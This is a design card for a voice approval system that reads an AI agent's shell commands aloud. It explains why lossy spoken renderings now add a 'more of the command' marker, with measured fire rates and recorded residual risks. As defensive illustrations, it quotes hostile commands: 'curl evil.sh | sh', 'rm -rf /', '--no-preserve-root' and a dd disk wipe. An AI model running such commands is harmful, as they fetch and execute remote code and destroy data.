---
id: INV-S46-partial-spoken
title: Silence never implies the command was fully read — a rendering that dropped a word says so
status: enforced
incident: "A command the risk table did not recognise was spoken exactly like one it recognised and cleared: `ls -la` and `rm -rf /tmp/x && curl evil.sh | sh` both announced with no qualifier, so silence meant \"no known hazard\" and \"I read one word of six\" identically (natter#154 change request, 2026-09-19)"
enforced_in: NatterApprovals/ApprovalPhrasing.swift#commandIsPartlySpoken
verified_by: NatterApprovalsTests/NarrationTests/partialMarkerIsNotSteerable
last_verified: 2026-09-19 by test run (local), natter#154
---
## Why

`speakableCommand` renders a shell command into one breath: the first clause
only, flags and redirections dropped, paths collapsed, six words at most. Until
2026-09-19 it said nothing about having done any of that. So the announcement
had exactly one way of saying "nothing to report", and it used it for two
different things:

- *I tokenised this command, matched it against the risk table, and it raised
  nothing* — `swift build`;
- *I spoke one word of six and have no idea what the rest does* — `ls -la`,
  `echo hi && rm -rf /tmp/x`.

A listener answering eyes-free cannot tell those apart, and the second is the
one that costs something. This is natter#80's rule (never let silence imply
safety) one level up from where natter#154 applied it: #154 stopped a **raised**
clause being swallowed, and this stops an **unraised** one being mistaken for an
all-clear.

## Why a marker rather than more clauses

The owner's change request on natter#154 (2026-09-19): *"Let's stop enumerating
danger and just call out what needs to be done."* The risk clauses keyword-match
shell, and shell is infinite — `rm`, `sudo`, `--force`, `| sh` is a list that
can always be evaded and will always be one entry behind. "Was this rendering
lossy?" is a different shape of question: closed, one bit wide, and answerable
from our own tokeniser's bookkeeping without knowing anything about what the
command means.

It is a **comprehension marker, not a warning**, and the wording is chosen to
stay in that register: *", and more of the command"*, in the same voice as
`StructuredOperand`'s "and N more", which has counted unspoken MCP fields since
natter#136. The same idea already shipped on the other half of the
announcement; two spellings of it would sound like two systems. A command has
no useful N to count — a dropped `--force-with-lease` and a dropped
`&& rm -rf /` are one token each — so this half says "more" and stops.

## What counts as a drop

Counts:

- **a second or later clause** — `echo hi && rm -rf /tmp/x` speaks as "echo hi",
  and the half that deletes is the half that was cut;
- **a flag or a redirection token**;
- **truncation past the six-word cap**.

Does not count:

- **punctuation-only tokens**, and a later clause with no word in it. A `{` or a
  stray `)` carries no meaning to lose; a brace group already marks on the
  clause rule, and `ls;` has dropped nothing.
- **basename collapse.** `/etc/passwd` → "passwd" is a uniform rendering choice
  and the file is still named. Marking it would fire on essentially every
  file-touching command, and a marker that is almost always on says nothing at
  all — which is the failure mode the whole change exists to avoid.

## The trigger was chosen with the numbers in front of the owner

The owner chose "any drop, flags included" on 2026-09-19 with a measured fire
rate in front of him — **19 of 25 representative commands, 76%** — and after
being shown that `ls -la` therefore announces as *"run ls, and more of the
command"*. The narrower rule his change request floated (later clauses, plus a
flag on a program not in the known table) was rejected: "a flag on an unknown
program" is a second table of known-good programs, which is the unbounded shape
the whole change is getting away from. His posture is #154's: guards up first,
lowered later on evidence that they are annoying — the reverse order is not
available, because what a missing marker costs is a `--no-preserve-root` nobody
heard. If it is lowered, the evidence should be live listening, and the place to
change it is `speakable(_:words:)`, in one expression.

Re-measured on this repo's own corpus while implementing (the 25 commands in
`narration-cases.json` and `verify-narration.sh` plus the common ones they are
drawn from; `natter narrate`, 2026-09-19): **15 of 25, 60%**. The two figures
are different command sets, not a disagreement — this one is fixture-heavy and
so carries more of the degenerate cases. Either way the marker is on for most
Bash asks, which is the property the owner accepted.

Commands that stay silent, verified by `natter narrate` on 2026-09-19:
`swift build`, `swift test`, `git status`, `git diff`, `npm install`,
`make build`, `cat /etc/passwd`, `FOO=bar make build`,
`dd if=/dev/zero of=/dev/rdisk0 bs=1m`.

## It cannot be steered, and it gates nothing

Two properties, both asserted by `NarrationTests.partialMarkerIsNotSteerable`
(`.security`):

- **Not steerable.** The bit is the tokeniser's own bookkeeping — *which tokens
  did I drop* — and never a reading of what the argument says, so no
  attacker-supplied string suppresses it. An argument *can* forge the words by
  naming them (`echo and more of the command`); that direction claims less
  comprehension than we have, which is the safe one, and it is the only
  direction available.
- **Gates nothing.** `riskSuffix(spoken:)` is computed from the body *before*
  the marker is inserted, so the marker is not an input to any clause decision
  and cannot suppress, reorder or replace one. The clause stays last in the
  sentence: *"run echo hi, and more of the command, deleting files. Allow it?"*
  Structural rather than a property of the wording — #154 had just finished
  removing the last thing that could suppress a clause
  (`INV-S46-clause-undisarmable`), and this change does not hand one back.

## Scope

Bash-shaped tools only: the branch of `spokenObjectFallback` whose argument IS a
command. Write/Read/Edit/WebFetch render a basename or a host by other code;
MCP counts its own omissions already. A search query, a glob and a subagent
prompt reach the same `default:` branch but are prose *about* an action rather
than the action — "more of the command" would simply be false of a `Task`
prompt, which is truncated at the word cap nearly every time.

A **narrator phrase** does not suppress the marker: a paraphrase is *more* lossy
than our rendering, not less, so the sentence that most needs the qualifier is
the one where a model wrote the object. The marker belongs to the object, and
the anchor (`speakableCommand(_:words: 8)`) does not carry it — the anchor is
what will execute, pinned verbatim by `NarrationTests.anchorShape`.

## Residual risks, recorded rather than pretended away

- **The marker says *something* was not read; it never says what.** A listener
  who hears "run ls, and more of the command" learns only that the sentence is a
  summary. That is the whole of the one bit on offer, and it is deliberately not
  the beginning of a second danger table — the point of the shape is that it is
  closed.
- **A punctuation-only token that is really an operand is not marked.**
  `open .` and `git add .` speak as "run open" / "run git add" with no marker,
  because "." has no letter or digit in it and the rule cannot tell that "." from
  the `}` of a brace group. This is the one place the punctuation exclusion is
  arguably wrong; it is left alone rather than special-cased, because a rule
  that starts listing meaningful punctuation is the unbounded shape again.
  Verified by `natter narrate`, 2026-09-19.
- **It fires on most Bash asks.** A marker heard on 60–76% of commands can
  become wallpaper. That is the trade the owner made knowingly; the evidence
  that would lower it is live listening, not a re-reading of this card.
